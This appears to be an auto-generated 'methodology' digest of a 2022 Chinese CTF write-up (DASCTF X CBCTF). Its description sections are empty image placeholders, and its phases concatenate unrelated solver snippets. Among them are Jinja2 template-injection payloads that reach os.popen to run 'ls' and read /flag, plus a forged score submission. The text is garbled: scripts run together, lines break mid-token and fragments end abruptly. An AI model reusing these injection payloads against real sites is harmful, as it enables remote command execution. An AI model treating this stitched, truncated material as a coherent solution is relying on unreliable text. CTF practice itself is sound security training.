# DASCTF X CBCTF 2022｜ 九月挑战赛官方Write Up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2F0800A4F541D205`
> Repository: Dest1ny-Sec/Des-CTF-Knowledge
> Original path: CTF大赛WP集合/articles/DASCTF_X_CBCTF_2022｜_九月挑战赛官方Write_Up.full.md
> Source: https://github.com/Dest1ny-Sec/Des-CTF-Knowledge/blob/f10349b4800ec704f7b2514618bc20ea97da5119/CTF大赛WP集合/articles/DASCTF_X_CBCTF_2022｜_九月挑战赛官方Write_Up.full.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF大赛WP集合
**Difficulty:** 

## Description

[图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除]

## Concept

[图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除] [图片已移除]

## Objective

Reproduce the documented solution for DASCTF X CBCTF 2022｜ 九月挑战赛官方Write Up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, gdb, strings, file, tshark, gmpy2, sage

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** from hashlib import md5
import requests
import time

url = "http://node4.buuoj.cn:
28177/check.php"

def getFlag():
    data = {
        "score": 1000000,
        "checkCode": md5("1000000DASxCBCTF_wElc03e".encode()).hexdigest(),
        "tm": int(time.time())
    }
    res = requests.post(url, data = data)
    return res.text

if __name__ == '__main__':
    print(getFlag())
output = '''{% print "".__class__.__bases__[0].__subclasses__()%}'''[::-1]
print(output)
import json

a = """
...
"""

num = 0
allList = []

result = ""
for i in a:
    if i == ">":
        result += i
        allList.append(result)
        result = ""
    elif i == "n" or i == ",":
        continue
    else:
        result += i
        
for k,v in enumerate(allList):
    if "os._wrap_close" in v:
        print(str(k)+"--->"+v)
#返回结果:
132---> 
{% print "".__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['popen']('ls').read()%}

}%)(daer.)'galf/ ln'(]'nepop'[__slabolg__.__tini__.]231[)(__sessalcbus__.]0[__sesab__.__ssalc__."" tnirp %{
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.T

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```plain
from string import ascii_uppercase as uppercase
from itertools import cycle
import hashlib

table = dict()
for ch in uppercase:
    index = uppercase.index(ch)
    table[ch] = uppercase[index:] + uppercase[:
index]

deTable = {'A': 'A'}
start = 'Z'
for ch in uppercase[1:]:
    index = uppercase.index(ch)
    deTable[ch] = chr(ord(start) + 1 - index)

def deKey(key):
    return ''.join([deTable[i] for i in key])

def encrypt(plainText, key):
    result = []
    # 创建cycle对象，支持密钥字母的循环使用
    currentKey = cycle(key)
    for ch in plainText:
        if 'A'  usbdata.txt
from PIL import Image
str = "4f5150514f00514f52515100514f525151004f50514f5150004f5151525052004f5150514f5250520051514f5250004f5151004f5151005151004f5151004f5151005151004f51504f5150004f5150514f5250520051514f5250004f5150514f525052004f5151004f5151525052004f5151505252004f5150514f004f51515052520051514f5250004f50514f5150004f515150525200514f525151004f51504f5150004f50514f5150004f5150514f525052004f5150514f525052004f50514f5150004f50514f5150005151004f5150514f004f5150514f525052004f51504f5150004f5151525052004f5151525052004f50514f51500051510051514f5250004f51504f5150004f5151505252004f5151525052004f5150514f5250520051514f5250004f5150514f00514f525151004f5150514f5250520051514f52500051510051514f5250004f5151004f5150514f525052004f5151525052005151004f50514f5150004f5151525052004f5151525052004f51515052520051514f5250004f5150514f525052004f5151505252004f515100514f525151004f51504f5150004f51515250520051514f525000514f525151004f5150514f525052004f5151505252004f51504f5150004f50514f5150004f5151525052004f5150514f525052004f51504f515000514f5251510051514f5250004f51504f515000514f525151005151004f5151505252004f5151004f5151505252004f51504f5150004f50514f5150004f51515052520051514f5250004f5150514f525052004f5150514f004f5150514f525052004f515152505200514f525151004f5150514f004f5150514f5250520051514f5250004f5151505252004f5151004f5151505252004f51515052520051514f525000514f525151004f51515052520051514f5250004f51504f5150004f515100"
img = Image.new('RGB', (len(str), len(str)))
i = 0
j = 5
print(len(str))
for n in range(len(str) // 2 -1):
    print(str[n*2:(n+1)*2])
    if str[n*2:(n+1)*2] == '4f':
        for k in range(6):
            i += 1
            img.putpixel((i, j), (255, 255,255 ))

    if str[n*2:(n+1)*2] == '51':
        for k in range(6):
            j += 1
            # r, g, b = img.getpixel((i, j))
            img.putpixel((i, j), (255, 255, 255))
    if str[n*2:(n+1)*2] == '50':
        for k in range(6):
            i -= 1
            # r, g, b = img.getpixel((i, j))
            img.putpixel((i, j), (255, 255, 255))
    if str[n*2:(n+1)*2] == '52':
        for k in range(6):
            j -= 1
            # r, g, b = img.getpixel((i, j))
            img.putpixel((i, j), (255, 255, 255))
    if str[n*2:(n+1)*2] == '00':
        j = 5
        i = i + 10
img.show()
2445986771771386879020650435885512839951630986248616789159906807439648035983463410703506828942860700640637
import binascii
from libnum import *
flag=2445986771771386879020650435885512839951630986248616789159906807439648035983463410703506828942860700640637
print(n2s(flag))
import libnum
f = open("keyboard.pcapng","rb").read()
pos = 1340
draws = ["622488","22","62426","624624","26822","642624","22684","622","62426848","622848"]
chars = ["0","1","2","3","4","5","6","7","8","9"]
c = ""
while(pos < len(f)):
 data = f[pos+57]
 if(data == 0x52):
 c += "8"
 elif(data == 0x51):
 c += "2"
 elif(data == 0x50):
 c += "4"
 elif(data == 0x4f):
 c += "6"
 elif(data == 0):
 c += " "
 pos += 0x80
c = c.split(" ")[:-1]
ans = ""
for i in c:
 ans += chars[draws.index(i)]
print(libnum.n2s(int(ans)))
mask0:(i+j) % 2
mask1:j % 2
mask2:i % 3
mask3:(i+j) % 3
mask4:(i//3+j//2)%2
mask5:(i*j)%3+(i*j)%2
mask6:((i*j)%3+i*j)%2
mask7:((i*j)%3+i+j)%2
mask8:(i*j) % 2
mask9:(i*j) % 3
mask10:(i^j) % 3
mask11:(i^j) % 2
mask12:(i//3+j//2)%3
mask13:(i^j)%3+(i^j)%2
mask14:((i^j)%3+i^j)%2
mask15:((i^j)%3+i+j)%2
import paho.mqtt.client as mqtt

client = mqtt.Client()
client.connect("127.0.0.1",1883,60)

data=''
for i in range(0x100):
    data+=chr(i)

client.publish('ctf/misc',data)
from Crypto.Util.number import *
im
```

## Source

- Repository: `Dest1ny-Sec/Des-CTF-Knowledge`
- Path: `CTF大赛WP集合/articles/DASCTF_X_CBCTF_2022｜_九月挑战赛官方Write_Up.full.md`
- Commit: `f10349b4800ec704f7b2514618bc20ea97da5119`
- URL: https://github.com/Dest1ny-Sec/Des-CTF-Knowledge/blob/f10349b4800ec704f7b2514618bc20ea97da5119/CTF大赛WP集合/articles/DASCTF_X_CBCTF_2022｜_九月挑战赛官方Write_Up.full.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
